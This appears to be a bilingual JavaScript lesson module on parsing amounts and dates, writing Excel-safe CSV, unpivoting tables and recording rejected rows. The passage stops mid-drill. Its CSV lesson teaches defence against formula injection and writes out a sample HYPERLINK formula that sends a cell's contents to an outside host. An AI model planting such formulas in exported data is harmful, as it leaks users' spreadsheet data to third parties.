// JavaScript week 19, day 2 — from texts to values, and back to a file: numbers, dates, a CSV that Excel does not spoil, a wide table made long, and rows that were rejected.
// Checked 2027-01-02 in Node 24. What Excel does to the values was seen in Excel 16 on Windows 11 with English settings; other settings read dates and separators in another way.
const { B, L, P, C, W, D, G, M, Q, T, O, R } = require('../lib');
module.exports = {
  title: B('من نصوص إلى قيم، ثم إلى ملف', 'From texts to values, and into a file'),
  goal: B('تحوّل المبالغ والتواريخ بلا تخمين، وتكتب CSV لا يفسده Excel ولا يخترقه أحد، وتجعل الجدول العريض طويلاً، وتعيد المرفوض ومعه سببه.',
        'You turn amounts and dates into values without guessing, write a CSV that Excel does not spoil and nobody can abuse, make a wide table long, and send back what was rejected with its reason.'),
  learn: [
    L(B('‏«1,840» كم هو؟', '“1,840”: how much is it?'),
      B('ألف وثمانمئة وأربعون، أم واحد وثمانية أعشار؟ **يعتمد على من كتبه.** في ملف إنجليزي الفاصلة تفصل الآلاف. وفي ملف ألماني هي علامة الكسور. ولا يعرف الكود أيهما من هذا النص وحده.\n\n```text\n1,840.00     1.840,00     1 840,00     ١٨٤٠٫٠٠     SAR 1,840     (1,840.00)     1,840.00-\n```\n\nكلها يرسلها محاسبون حقيقيون. والأقواس، أو الناقص في الآخر، تعني **سالب**.\n\n**فلا تكتب دالة تخمّن، بل دالة تُخبَر:** الفاصل العشري جزء من بطاقة المورّد. ثم:\n\n1. حوّل الأرقام العربية `٠١٢` إلى `012`، و`٫` إلى نقطة، و`٬` إلى فاصلة.\n2. احذف رمز العملة **الذي تعرفه**، والمسافات. لا «كل ما ليس رقماً»: ‏`12 x 250 g` تصير عندها 12250.\n3. احذف فاصل الآلاف، واجعل الفاصل العشري نقطة.\n4. **افحص ما بقي:** أرقام ونقطة واحدة على الأكثر. غير ذلك خطأ، لا صفر.\n5. اجعله هللات، رقماً صحيحاً.\n\n**والفراغ ليس صفراً.** ‏`Number("")` تعطي 0. سعر غير مكتوب يصير مجاناً. الفراغ `null`، ومن يستعمله يقرر.\n\n**وفاصل الآلاف يفحص نفسه:** بعده ثلاثة أرقام دائماً. فإن رأيت `92,50` وقيل لك إن الفاصلة للآلاف، فالبطاقة خاطئة أو تغيّر الملف. ارفض.',
        'One thousand eight hundred and forty, or one and eight tenths? **It depends on who wrote it.** In an English file the comma separates the thousands. In a German one it is the sign for decimals. And the code cannot know which from this text alone.\n\n```text\n1,840.00     1.840,00     1 840,00     SAR 1,840     (1,840.00)     1,840.00-      and the same in Arabic digits\n```\n\nReal accountants send all of these. And the brackets, or a minus at the end, mean **negative**.\n\n**So do not write a function that guesses, but one that is told:** the sign for decimals is part of the card of the supplier. And then:\n\n1. Turn the Arabic digits into `012`, and the Arabic signs for decimals and thousands into a dot and a comma.\n2. Take away the sign of the currency **that you know**, and the spaces. Not “all that is no digit”: then `12 x 250 g` becomes 12250.\n3. Take away the separator of the thousands, and make the sign for decimals a dot.\n4. **Check what is left:** digits, and at most one dot. Anything else is an error, and not a zero.\n5. Turn it into halalas, a whole number.\n\n**And nothing is not zero.** `Number("")` gives 0. So a price that was not written becomes free of charge. An empty field is `null`, and whoever uses it decides.\n\n**And the separator of the thousands checks itself:** there are always three digits after it. So if you see a `92,50` and were told that the comma is for thousands, the card is wrong, or the file has changed. Refuse it.'),
      `const DIGITS = "٠١٢٣٤٥٦٧٨٩", plainDigits = text => [...text].map(c => DIGITS.includes(c) ? DIGITS.indexOf(c) : c === "٫" ? "." : c === "٬" ? "," : c).join("");
const isNumber = text => text !== "" && text !== "." && text.split(".").length <= 2 && [...text].every(c => c === "." || (c >= "0" && c <= "9"));

function toHalalas(text, decimal = ".") {                                 // null: nothing was written. An error: I do not understand it
  let t = plainDigits(text).replace("SAR", "").replaceAll("\\u00A0", " ").trim();
  if (t === "") return null;
  const negative = (t.startsWith("(") && t.endsWith(")")) || t.startsWith("-") || t.endsWith("-");
  if (negative) t = t.startsWith("(") ? t.slice(1, -1) : t.replace("-", "");
  const [whole, ...rest] = t.trim().split(decimal), groups = whole.split(decimal === "." ? "," : ".").flatMap(part => part.split(" "));
  const fits = groups.length === 1 || (groups[0].length <= 3 && groups.slice(1).every(group => group.length === 3));
  const clean = [groups.join(""), ...rest].join(".");
  if (!fits || rest.length > 1 || !isNumber(clean)) throw new Error(\`"\${text}" is not an amount\`);
  return Math.round(Number(clean) * 100) * (negative ? -1 : 1);
}
for (const text of ["1,840.00", "SAR 92.5", "(120.00)", "35.50-", "١٬٨٤٠٫٥", ""]) console.log(text.padStart(10), "->", toHalalas(text));
console.log("with a comma for decimals:", toHalalas("1.840,00", ","), toHalalas("1 840,5", ","));
for (const text of ["92,50", "12 x 250 g", "1.2.3", "free", "-"]) { try { console.log(toHalalas(text)); } catch (error) { console.log(error.message); } }`,
      B('حذف الكود كل ما ليس رقماً، فصار `92.50` عند مورّد واحد 9250 ريالاً. اكتُشف حين رُفض الشيك.', 'The code took away all that was no digit, and for one supplier `92.50` became 9250 riyals. It was found when the cheque was refused.'), { run: 'js' }),
    L(B('‏02/01/2027: يناير أم فبراير؟', '02/01/2027: January or February?'),
      B('الثاني من يناير، أم الأول من فبراير؟ الاثنان تاريخ صحيح. **ولهذا هو أخطر خطأ في هذا الأسبوع:** لا يُرفض شيء، وكل تاريخ حتى اليوم 12 من الشهر يتبدّل بصمت.\n\n**كيف نعرف؟ من العمود كله، لا من خلية:**\n\n| ما نراه في العمود | ما نعرفه |\n|---|---|\n| ‏`25/01/2027` مرة واحدة | اليوم أولاً |\n| ‏`01/25/2027` مرة واحدة | الشهر أولاً |\n| الاثنان معاً | **قف:** ملف جُمع من مصدرين |\n| كل الأرقام حتى 12 | لا نعرف. اسأل، واكتبه في البطاقة |\n\n**وما يأتي فيه السنة أولاً** ‏`2027-01-02` لا شك فيه. هذا ما تكتبه أنت دائماً.\n\n**ولا تعطِ النص إلى `new Date(text)`.** تقرأ `02/01/2027` على الطريقة الأمريكية: الأول من فبراير، بلا أن تقول. قطّع النص بنفسك إلى ثلاثة أرقام، ثم افحص: هل يوجد هذا اليوم؟ ‏`31/02` مكتوب في ملفات كثيرة.\n\n**وتاريخ لا وقت له يبقى نصاً** ‏`"2027-01-02"`. إن صار `Date` صار لحظة في منطقة زمنية، وقد يُطبع يوماً قبله. والنص يُرتّب أبجدياً ترتيباً صحيحاً.\n\n**وسؤال رخيص يكشف الكثير:** هل التاريخ في المستقبل؟ هل هو قبل أن تُفتح الشركة؟ مبيعات ديسمبر كلها يجب أن تكون في ديسمبر.',
        'The second of January, or the first of February? Both are real dates. **That is why this is the most dangerous mistake of the week:** nothing is refused, and every date up to the 12th of a month is changed in silence.\n\n**How do we find out? From the whole column, and not from a cell:**\n\n| What we see in the column | What we know |\n|---|---|\n| `25/01/2027` once | the day comes first |\n| `01/25/2027` once | the month comes first |\n| both of them | **stop:** the file was put together from two sources |\n| no number above 12 | we do not know. Ask, and write it on the card |\n\n**And with the year first** as in `2027-01-02` there is no doubt. That is what you always write yourself.\n\n**And do not hand the text to `new Date(text)`.** It reads `02/01/2027` the American way: the first of February, without a word. Cut the text into three numbers yourself, and then check: is there such a day? Many files have a `31/02` in them.\n\n**And a date without a time stays a text,** `"2027-01-02"`. If it becomes a `Date`, it is a moment in a time zone, and may be printed as the day before. And as texts they sort in the right order.\n\n**And a cheap question finds a lot:** is the date in the future? Is it before the company opened? All sales of December should be in December.'),
      `const parts = text => text.trim().split(/[-/.]/).map(Number);          // cut at - or / or . (what stands between the / / is next week's topic)
const exists = (y, m, d) => { const date = new Date(Date.UTC(y, m - 1, d)); return date.getUTCFullYear() === y && date.getUTCMonth() === m - 1 && date.getUTCDate() === d; };
const iso = (y, m, d) => \`\${y}-\${String(m).padStart(2, "0")}-\${String(d).padStart(2, "0")}\`;

function findOrder(texts) {                                              // ask the whole column
  const all = texts.map(parts), dayFirst = all.some(([a]) => a > 12 && a <= 31), monthFirst = all.some(([, b]) => b > 12);
  if (all.every(([a]) => a > 31)) return "ymd";
  if (dayFirst && monthFirst) throw new Error("some have the day first, and some the month: two sources?");
  if (!dayFirst && !monthFirst) throw new Error("no number is above 12: I cannot tell. Please say dmy or mdy");
  return dayFirst ? "dmy" : "mdy";
}
function toDay(text, order) {
  const values = parts(text), at = letter => values[order.indexOf(letter)];
  if (values.length !== 3 || !exists(at("y"), at("m"), at("d"))) throw new Error(\`there is no day "\${text}"\`);
  return iso(at("y"), at("m"), at("d"));
}
const column = ["02/01/2027", "25/01/2027", "9/1/2027"], order = findOrder(column);
console.log(order, column.map(text => toDay(text, order)));
console.log("new Date says:", new Date("02/01/2027").toDateString());
for (const texts of [["02/01/2027", "03/01/2027"], ["25/01/2027", "01/25/2027"]]) { try { findOrder(texts); } catch (error) { console.log(error.message); } }
try { toDay("31/02/2027", "dmy"); } catch (error) { console.log(error.message); }`,
      B('جُرّب البرنامج في آخر الشهر، وعمل: كل الأيام فوق 12. ثم جاء أول الشهر التالي، فسُجّلت مبيعات أسبوع كامل في أشهر لم تأتِ بعد.', 'The program was tried at the end of the month, and worked: all days were above 12. Then the next month began, and the sales of a whole week were booked in months that had not come yet.'), { run: 'js' }),
    L(B('ملف لا يفسده Excel', 'A file that Excel does not spoil'),
      B('كتبت ملفاً سليماً. فتحته هدى بنقرتين، فتغيّر. فتحنا ملفاً كهذا في Excel 16:\n\n| في الملف | ما صار إليه |\n|---|---|\n| `007` | ‏7. ضاعت الأصفار |\n| `0500000000` | ‏500000000، ويُعرض `5E+08` |\n| `1234567890123456789` | ‏1234567890123450000. **ضاعت أرقام، ولن تعود** |\n| `1-2` | الأول من فبراير |\n| `1e5` | ‏100000 |\n| `=1+1` | ‏**2. نُفّذت** |\n| اسم عربي، بلا BOM | حروف لاتينية غريبة |\n\n**ما بيدك:** ‏BOM في أول الملف، و`\\r\\n` في آخر السطور، وفاصل يناسب جهاز من سيفتحه، واقتباس عند الحاجة. **والاقتباس لا يمنع التحويل:** ‏`"007"` تصير 7 أيضاً.\n\n**ما ليس بيدك:** أن تقول «هذا نص». لا مكان لذلك في CSV. فإن كان في الملف هاتف أو رمز صنف وسيفتحه إنسان، فأعطه ملف Excel حقيقياً (بعد غد). و**CSV بين برنامجين** يبقى ممتازاً.\n\n**والسطر السادس خطر حقيقي.** زبون كتب في خانة الاسم: `=HYPERLINK("https://…"&A1,"open")`. صدّرت الأسماء إلى CSV، وفتحته هدى: صار رابطاً يحمل خلية من جدولها. يسمى **حقن الصيغ**. فأي نص من خارجك يبدأ بـ`=` أو `+` أو `-` أو `@` تسبقه علامة `\'`. تظهر العلامة للعين، وهذا ثمن مقبول. **وفي بلاد أخرى يقطع Excel عند `;`.** جرّبناه: النص `cancel;=6+6` صار خليتين، وفي الثانية صيغة. فنضع العلامة أيضاً بعد كل `;` وكل سطر جديد داخل النص، كما في القالب أدناه. **والأرقام الحقيقية لا تُمس:** ‏`-5` من حسابك أنت رقم.',
        'You wrote a sound file. Huda opened it with a double click, and it changed. We opened such a file in Excel 16:\n\n| In the file | What became of it |\n|---|---|\n| `007` | 7. The zeros are gone |\n| `0500000000` | 500000000, and it is shown as `5E+08` |\n| `1234567890123456789` | 1234567890123450000. **Digits are lost, and do not come back** |\n| `1-2` | the first of February |\n| `1e5` | 100000 |\n| `=1+1` | **2. It was carried out** |\n| a name in Arabic, without a BOM | strange Latin letters |\n\n**What is in your hands:** a BOM at the start of the file, `\\r\\n` at the end of the lines, a separator that suits the computer of the one who opens it, and quotes where they are needed. **And quotes do not stop the change:** a `"007"` becomes 7 as well.\n\n**What is not in your hands:** to say “this is text”. CSV has no place for that. So if there is a phone or a product code in the file, and a person will open it, give them a real Excel file (the day after tomorrow). And **between two programs** CSV stays excellent.\n\n**And the sixth line is a real danger.** A customer wrote into the field for the name: `=HYPERLINK("https://…"&A1,"open")`. You exported the names as CSV, and Huda opened it: now it is a link that carries a cell of her table. This is called **formula injection**. So each text from outside that begins with `=`, `+`, `-` or `@` gets a `\'` in front. The eye sees that mark, and it is a fair price. **And in other countries Excel cuts at a `;`.** We tried it: the text `cancel;=6+6` became two cells, and the second one was a formula. So the mark also goes after each `;` and each line break inside a text, as in the template below. **And real numbers are not touched:** a `-5` of your own sums is a number.'),
      `function toCsv(rows, { separator = ",", forExcel = false } = {}) {
  const field = value => {
    if (value === null || value === undefined) return "";
    if (typeof value === "number") return String(value);                      // ours: it may begin with a minus
    let text = String(value);
    if (forExcel && ["=", "+", "-", "@", "\\t", "\\r"].includes(text[0])) text = \`'\${text}\`;      // somebody else wrote it
    const quote = [separator, '"', "\\n", "\\r"].some(c => text.includes(c)) || text !== text.trim();
    return quote ? \`"\${text.replaceAll('"', '""')}"\` : text;
  };
  return (forExcel ? "\\uFEFF" : "") + rows.map(row => row.map(field).join(separator) + "\\r\\n").join("");
}
const rows = [["id", "name", "note", "balance"], [1001, "Maha, Olaya", 'said "before noon"', -5], [1002, '=HYPERLINK("https://example.com/?x="&A1,"open")', "+966", null]];
console.log(toCsv(rows));
const file = toCsv(rows, { forExcel: true });
console.log(file.slice(1));
console.log("the first letter is the BOM:", file.codePointAt(0) === 0xFEFF, "| bytes in UTF-8:", [...new TextEncoder().encode(file[0])].map(b => b.toString(16)).join(" "));`,
      B('أُرسلت قائمة هواتف العملاء إلى شركة رسائل بعد أن «نظر إليها أحدهم في Excel وحفظها». بلا صفر في أولها، لم تصل رسالة واحدة.', 'The list of phones was sent to a messaging company after somebody “had a look at it in Excel and saved it”. Without the zero in front, not one message arrived.'), { run: 'js' }),
    L(B('من عريض إلى طويل', 'From wide to long'),
      B('جدول يحبه الإنسان:\n\n```text\nitem,Olaya,Malqa,Airport\nHouse blend,12,7,30\nDecaf,3,,5\n```\n\nولا يحبه البرنامج. كم بعنا في الملقا؟ عمود. كم من الديكاف؟ صف. وفُتح فرع رابع؟ **عمود جديد، وكل كود يتغيّر.** البرنامج يريده طويلاً: كل سطر حقيقة واحدة.\n\n```text\nitem,branch,bags\nHouse blend,Olaya,12\nHouse blend,Malqa,7\n…\n```\n\nالآن الفرع **قيمة** لا اسم عمود، والفرع الرابع سطور جديدة لا كود جديد. يسمى هذا التحويل *unpivot*، وهو حلقة داخل حلقة.\n\n**وثلاثة أماكن يضيع فيها شيء:**\n\n1. **الخلية الفارغة:** لم نبع، أم لم يُرسل الرقم؟ لا تكتب صفراً من عندك. إما أن تتخطاها، أو تسأل.\n2. **عمود `Total`** في آخر الجدول ليس فرعاً. من يأخذ «كل ما بعد العمود الأول» يضاعف كل شيء.\n3. **صف `Total`** مثله تماماً.\n\n**والاختبار مجاني:** مجموع الطويل يساوي مجموع العريض. وعمود المجموع الذي حذفته هو مجموع ضبط جاهز لكل صف: قارن به قبل أن ترميه.\n\nوالعودة، من طويل إلى عريض، لعين الإنسان في آخر الطريق. ‏`Object.groupBy` من الأسبوع الرابع تفعل نصفها.',
        'A table that people like:\n\n```text\nitem,Olaya,Malqa,Airport\nHouse blend,12,7,30\nDecaf,3,,5\n```\n\nAnd a program does not. How much did we sell in Malqa? A column. How much decaf? A row. And a fourth branch opened? **A new column, and all code changes.** A program wants it long: each line is one fact.\n\n```text\nitem,branch,bags\nHouse blend,Olaya,12\nHouse blend,Malqa,7\n…\n```\n\nNow the branch is a **value**, and not the name of a column, and a fourth branch is new lines and no new code. This change is called *unpivot*, and it is a loop in a loop.\n\n**And there are three places where something gets lost:**\n\n1. **The empty cell:** did we sell nothing, or was the number not sent? Do not write a zero of your own. Either skip it, or ask.\n2. **A column `Total`** at the end of the table is no branch. Whoever takes “all after the first column” doubles everything.\n3. **A row `Total`** is just the same.\n\n**And the test is free:** the sum of the long one equals the sum of the wide one. And the column with the total, which you take away, is a control total for each row: compare with it before you throw it away.\n\nAnd the way back, from long to wide, is for the eyes of a person at the end of the road. The `Object.groupBy` of week four does half of it.'),
      `function unpivot([header, ...rows], { key, branches }) {
  const places = branches.map(name => [name, header.indexOf(name)]), totalAt = header.indexOf("Total");
  const strangers = header.filter(name => ![key, "Total", ...branches].includes(name));
  if (strangers.length > 0) throw new Error(\`I do not know these columns: \${strangers.join(", ")}\`);      // a fourth branch? Say so
  const long = [], empty = [], wrong = [];
  for (const row of rows) {
    const item = row[header.indexOf(key)];
    if (item === "Total") continue;
    let sum = 0;
    for (const [branch, i] of places) {
      if (row[i] === "") { empty.push(\`\${item} in \${branch}\`); continue; }
      long.push({ item, branch, bags: Number(row[i]) });
      sum += Number(row[i]);
    }
    if (totalAt >= 0 && sum !== Number(row[totalAt])) wrong.push(\`\${item}: I count \${sum}, and the file says \${row[totalAt]}\`);
  }
  return { long, empty, wrong };
}
const wide = [["item", "Olaya", "Malqa", "Airport", "Total"], ["House blend", "12", "7", "30", "49"], ["Decaf", "3", "", "5", "9"], ["Total", "15", "7", "35", "58"]];
const { long, empty, wrong } = unpivot(wide, { key: "item", branches: ["Olaya", "Malqa", "Airport"] });
console.log(long.map(({ item, branch, bags }) => \`\${item},\${branch},\${bags}\`).join("\\n"));
console.log("empty:", empty, "| wrong:", wrong);
const byBranch = Object.groupBy(long, one => one.branch);
console.log(Object.entries(byBranch).map(([branch, list]) => \`\${branch} \${list.reduce((sum, one) => sum + one.bags, 0)}\`).join(", "));`,
      B('فُتح فرع الدمام، وظهر عموده في الملف. لم يعرفه الكود فتخطاه بصمت، وقيل للمدير إن الفرع الجديد لا يبيع.', 'The branch in Dammam opened, and its column showed up in the file. The code did not know it and skipped it in silence, and the manager was told that the new branch sold nothing.'), { run: 'js' }),
    L(B('ما رُفض لا يُنسى', 'What was rejected is not forgotten'),
      B('من 1,204 صفوف رُفض 9. ماذا يحدث لها؟ إن طبعتها في الطرفية فقد ضاعت. **اكتبها في ملف**، فيه الصف كما جاء، وعمودان زيادة: رقم السطر، والسبب. يفتحه عمر، ويصلح تسع خلايا، ويعيده.\n\n**كل الأسباب للصف الواحد معاً.** السعر خطأ والتاريخ أيضاً؟ قلهما مرة واحدة، كما فعلت مع الطلب في الأسبوع الماضي.\n\n**وبعض الأخطاء تعود كل شهر.** المورّد يكتب `Yirgachefe` منذ سنتين، ولن يتوقف. لا تصلح ملفه بيدك كل شهر، ولا تكتب `if` لكل كلمة. ضع **جدول تصحيحات** بجانب الكود:\n\n```text\nfield,wrong,right\nitem,Yirgachefe,Yirgacheffe\nitem,House Blend 250,House blend\nbranch,Olaia,Olaya\n```\n\nملف يعدّله عمر، لا أنت. والبرنامج يقول كم مرة استعمل كل سطر. سطر لم يُستعمل منذ سنة يُحذف.\n\n**والملف الأصلي لا يُلمس. أبداً.** لا تصلحه فوق نفسه، ولا تحفظ فيه. اكتب الناتج باسم جديد. فإن اكتشفت بعد شهر أن تصحيحاً كان خاطئاً، أعدت التشغيل وانتهى الأمر.\n\n**ومتى توقف كل شيء؟** تسعة من ألف: خذ السليم، وأرسل التسعة. ستمئة من ألف: ليست صفوفاً خاطئة، بل **فهمك للملف** خاطئ. ضع حداً، مثل 5%، وقف عنده ولا تكتب شيئاً.',
        'Of 1,204 rows 9 were rejected. What happens to them? If you print them in the terminal, they are lost. **Write them into a file,** with the row just as it came, and two columns more: the number of the line, and the reason. Omar opens it, repairs nine cells, and sends it back.\n\n**All reasons for one row together.** Is the price wrong, and the date too? Say both at once, as you did with the order last week.\n\n**And some mistakes come back each month.** The supplier has written `Yirgachefe` for two years, and will not stop. Do not repair the file by hand each month, and do not write an `if` for each word. Put a **table of corrections** next to the code:\n\n```text\nfield,wrong,right\nitem,Yirgachefe,Yirgacheffe\nitem,House Blend 250,House blend\nbranch,Olaia,Olaya\n```\n\nIt is a file that Omar edits, and not you. And the program says how often it used each line. A line that was not used for a year is taken out.\n\n**And the original file is not touched. Ever.** Do not repair it over itself, and do not save into it. Write the result under a new name. So if you find out a month later that a correction was wrong, you run it again, and that is all.\n\n**And when do you stop everything?** Nine of a thousand: take the good ones, and send the nine back. Six hundred of a thousand: these are no wrong rows. It is **your understanding of the file** that is wrong. Set a limit, such as 5%, and stop there without writing anything.'),
      `const fixes = new Map([["item|Yirgachefe", "Yirgacheffe"], ["branch|Olaia", "Olaya"], ["item|Dekaf", "Decaf"]]), used = new Map();
const correct = (field, text) => {
  const key = \`\${field}|\${text}\`;
  if (!fixes.has(key)) return text;
  used.set(key, (used.get(key) ?? 0) + 1);
  return fixes.get(key);
};
const ITEMS = ["House blend", "Yirgacheffe", "Decaf"], BRANCHES = ["Olaya", "Malqa", "Airport"];

function clean(records, limit = 0.05) {
  const good = [], rejected = [];
  for (const raw of records) {
    const item = correct("item", raw.item), branch = correct("branch", raw.branch), bags = Number(raw.bags), why = [];
    if (!ITEMS.includes(item)) why.push(\`I do not know the item "\${raw.item}"\`);
    if (!BRANCHES.includes(branch)) why.push(\`I do not know the branch "\${raw.branch}"\`);
    if (raw.bags.trim() === "" || !Number.isInteger(bags) || bags < 0) why.push(\`"\${raw.bags}" is no number of bags\`);
    if (why.length === 0) good.push({ item, branch, bags });
    else rejected.push({ ...raw, why: why.join("; ") });                // as it came, with the reasons
  }
  if (rejected.length > records.length * limit) throw new Error(\`\${rejected.length} of \${records.length} rows are rejected. I think it is not the rows, and write nothing\`);
  return { good, rejected };
}
const records = [{ line: 2, item: "Yirgachefe", branch: "Olaia", bags: "4" }, { line: 3, item: "Tea", branch: "Malqa", bags: "x" }, { line: 4, item: "Decaf", branch: "Airport", bags: "2" }];
console.log(clean(records, 0.5));
console.log("corrections used:", Object.fromEntries(used), "| never used:", [...fixes.keys()].filter(key => !used.has(key)));
try { clean(records); } catch (error) { console.log(error.message); }`,
      B('كان البرنامج يحذف الصفوف الغريبة «كي لا تكسر التقرير». بعد سنة سأل مورّد لماذا لم تُدفع له 212 فاتورة.', 'The program deleted strange rows “so that they do not break the report”. After a year a supplier asked why 212 invoices had never been paid.'), { run: 'js' })
  ],
  practice: [
    P('اكتب في ملف CSV: ‏`007` و`1-2` و`1e5` ورقم هاتفك التجريبي `0500000000`. افتحه في برنامج الجداول عندك.', 'Write into a CSV file: `007`, `1-2`, `1e5` and the phone for practice `0500000000`. Open it in your spreadsheet program.', 'اكتب بجانب كل واحد ماذا صار. ثم احفظ الملف من هناك وافتحه بمحرر نصوص.', 'Write next to each what became of it. Then save the file from there, and open it in a text editor.'),
    P('احذف BOM من خيار `forExcel`، واكتب اسماً عربياً، وافتح الملف في Excel.', 'Take the BOM out of the option `forExcel`, write a name in Arabic, and open the file in Excel.', 'الملف سليم، وExcel هو من خمّن. أعد الأحرف الثلاثة ويعود الاسم.', 'The file is sound, and it was Excel that guessed. Put the three bytes back, and the name is back.'),
    P('خذ عمود تواريخ من ملف حقيقي، وشغّل عليه `findOrder`.', 'Take a column of dates from a real file, and run `findOrder` on it.', 'إن قال «لا أعرف» فاسأل من أرسله، واكتب الجواب في بطاقة المورّد.', 'If it says that it cannot tell, ask the sender, and write the answer on the card of the supplier.'),
    P('أضف إلى المثال الرابع فرعاً جديداً `Dammam` في العناوين وحدها.', 'Add a new branch `Dammam` to the fourth example, in the header only.', 'يتوقف ويذكر اسمه. هذا أفضل من تقرير هادئ ناقص.', 'It stops and names it. That is better than a calm report with something missing.'),
    P('اكتب جدول تصحيحات لعشرة أسماء تتكرر عندك خطأً: مدن أو أصناف.', 'Write a table of corrections for ten names that keep coming wrong to you: towns or products.', 'إن تجاوزت الثلاثين فالمشكلة في مكان الكتابة: قائمة يختار منها أفضل من خانة يكتب فيها.', 'If you get beyond thirty, the trouble is where they are typed: a list to choose from is better than a field to write in.'),
    P('أعطِ ملف المرفوضات لشخص لا يبرمج، واطلب منه إصلاح صف واحد بلا أن تشرح.', 'Give the file with the rejected rows to somebody who does not program, and ask them to repair one row without an explanation.', 'إن سألك «ماذا أفعل هنا؟» فالسبب المكتوب هو ما يحتاج إلى إصلاح.', 'If they ask “what do I do here?”, it is the written reason that needs the repair.')
  ],
  drills: [
    D(B('اكتب `toHalalas(text, decimal)`: ‏`decimal` هو `"."` أو `","`، والآخر فاصل الآلاف، وكذلك المسافة. يُقبل `SAR` في أي طرف، والأرقام العربية `٠-٩`، والسالب `-5` أو `5-` أو `(5)`. الفارغ `null`. وكل ما لا يُفهم يرمي خطأ فيه النص الأصلي: ومنه مجموعة آلاف ليست ثلاثة أرقام، وأكثر من رقمين بعد الفاصل العشري.', 'Write `toHalalas(text, decimal)`: `decimal` is `"."` or `","`, and the other one separates the thousands, as a space does. `SAR` may stand at either end, Arabic digits may come, and the negative is `-5`, `5-` or `(5)`. An empty text is `null`. Whatever is not understood throws an error that has the original text in it: also a group of thousands that has not three digits, and more than two digits after the sign for decimals.'),
      `function toHalalas(text, decimal) {
  return Number(text.replaceAll(",", "")) * 100;
}`,
      { test: `expect(["1,840.00", "92.5", "SAR 92.50", "1,234,567.89 SAR", "0.1", "7"].map(one => toHalalas(one, ".")), [184000, 9250, 9250, 123456789, 10, 700], "a dot for decimals");
expect(["1.840,00", "92,5", "1 840,50"].map(one => toHalalas(one, ",")), [184000, 9250, 184050], "a comma for decimals");
expect(["-5", "5-", "(1,005.25)", "SAR (5)"].map(one => toHalalas(one, ".")), [-500, -500, -100525, -500], "negative");
expect([toHalalas("", "."), toHalalas("  ", "."), toHalalas("SAR", ".")], [null, null, null], "nothing"); expect(toHalalas("\\u0661\\u0668\\u0664\\u0660", "."), 184000, "Arabic digits");
for (const [bad, decimal] of [["92,50", "."], ["12 x 250", "."], ["1.2.3", "."], ["1.234", "."], ["free", "."], ["-", "."], ["1,84,000", "."], ["1.84", ","], ["5.", "."], [".", "."]]) { let said = ""; try { said = \`got \${toHalalas(bad, decimal)}\`; } catch (error) { said = error.message.includes(bad) ? "refused" : error.message; } expect(said, "refused", JSON.stringify(bad)); }` },
      [B('امشِ بالترتيب: أرقام عربية، ثم `SAR` والمسافات، ثم السالب، ثم القطع عند `decimal`.', 'Go in order: Arabic digits, then `SAR` and spaces, then the negative, and then the cut at `decimal`.'), B('‏`onlyDigits = part => part !== "" && [...part].every(c => c >= "0" && c <= "9")` لكل مجموعة، وللكسر.', '`onlyDigits = part => part !== "" && [...part].every(c => c >= "0" && c <= "9")` for each group, and for the decimals.')],
      `function toHalalas(text, decimal) {
  const fail = () => { throw new Error(\`"\${text}" is not an amount\`); };
  const onlyDigits = part => part !== "" && [...part].every(c => c >= "0" && c <= "9");
  let t = [...text].map(c => { const n = c.codePointAt(0) - 0x0660; return n >= 0 && n <= 9 ? String(n) : c; }).join("").replace("SAR", "").trim();
  if (t === "") return null;
  let sign = 1;
  if (t.startsWith("(") && t.endsWith(")")) { sign = -1; t = t.slice(1, -1); }
  else if (t.startsWith("-")) { sign = -1; t = t.slice(1); }
  else if (t.endsWith("-")) { sign = -1; t = t.slice(0, -1); }
  const pieces = t.trim().split(decimal);
  if (pieces.length > 2) fail();
  const groups = pieces[0].replaceAll(" ", decimal === "." ? "," : ".").split(decimal === "." ? "," : "."), part = pieces[1] ?? "0";
  if (!groups.every(onlyDigits) || !onlyDigits(part) || part.length > 2) fail();
  if (groups.length > 1 && (groups[0].length > 3 || groups.slice(1).some(group => group.length !== 3))) fail();
  return sign * (Number(groups.join("")) * 100 + Number(part.padEnd(2, "0")));
}`),
    D(B('اكتب `toDays(texts)`: عمود تواريخ مفصولة بـ`/` أو `-`، مثل `2/1/2027` أو `2027-01-02`. أعد `{ order, days }`: ‏`order` هو `"ymd"` أو `"dmy"` أو `"mdy"` للعمود كله، و`days` نصوص مثل `"2027-01-02"`، و`null` ليوم لا وجود له. إن لم نستطع أن نعرف فـ`{ order: null, days: [] }`: لا رقم فوق 12، أو دليلان متعارضان.', 'Write `toDays(texts)`: a column of dates with `/` or `-` between the numbers, such as `2/1/2027` or `2027-01-02`. Return `{ order, days }`: `order` is `"ymd"`, `"dmy"` or `"mdy"` for the whole column, and `days` has texts such as `"2027-01-02"`, and `null` for a day that does not exist. If we cannot tell, it is `{ order: null, days: [] }`: no number above 12, or two signs that contradict each other.'),
      `function toDays(texts) {
  return { order: "mdy", days: texts.map(text => new Date(text).toISOString().slice(0, 10)) };
}`,
      { test: `expect(toDays(["2/1/2027", "25/1/2027"]), { order: "dmy", days: ["2027-01-02", "2027-01-25"] }, "the 25 tells it");
expect(toDays(["02-01-2027", "01-25-2027"]), { order: "mdy", days: ["2027-02-01", "2027-01-25"] }, "the other way round");
expect(toDays(["2027-01-02", "2027/1/9"]), { order: "ymd", days: ["2027-01-02", "2027-01-09"] }, "the year first");
expect(toDays(["2/1/2027", "3/1/2027"]), { order: null, days: [] }, "nobody can tell"); expect(toDays(["25/1/2027", "1/25/2027"]), { order: null, days: [] }, "two sources");
expect(toDays(["31/2/2027", "29/2/2028", "7/1/2027"]), { order: "dmy", days: [null, "2028-02-29", "2027-01-07"] }, "a day that does not exist");` },
      [B('حوّل كل نص إلى ثلاثة أرقام: ‏`text.replaceAll("/", "-").split("-").map(Number)`.', 'Turn each text into three numbers: `text.replaceAll("/", "-").split("-").map(Number)`.'), B('للفحص: ‏`new Date(Date.UTC(y, m - 1, d))`، ثم `toISOString().slice(0, 10)` يجب أن يساوي ما كتبته.', 'For the check: a `new Date(Date.UTC(y, m - 1, d))`, and its `toISOString().slice(0, 10)` has to equal what you wrote.')],
      `function toDays(texts) {
  const all = texts.map(text => text.replaceAll("/", "-").split("-").map(Number));
  const yearFirst = all.every(([a]) => a > 31), dayFirst = all.some(([a]) => a > 12), monthFirst = all.some(([, b]) => b > 12);
  const order = yearFirst ? "ymd" : dayFirst === monthFirst ? null : dayFirst ? "dmy" : "mdy";
  if (!order) return { order, days: [] };
  const days = all.map(values => {
    const [y, m, d] = ["y", "m", "d"].map(letter => values[order.indexOf(letter)]);
    const day = \`\${y}-\${String(m).padStart(2, "0")}-\${String(d).padStart(2, "0")}\`, date = new Date(Date.UTC(y, m - 1, d));
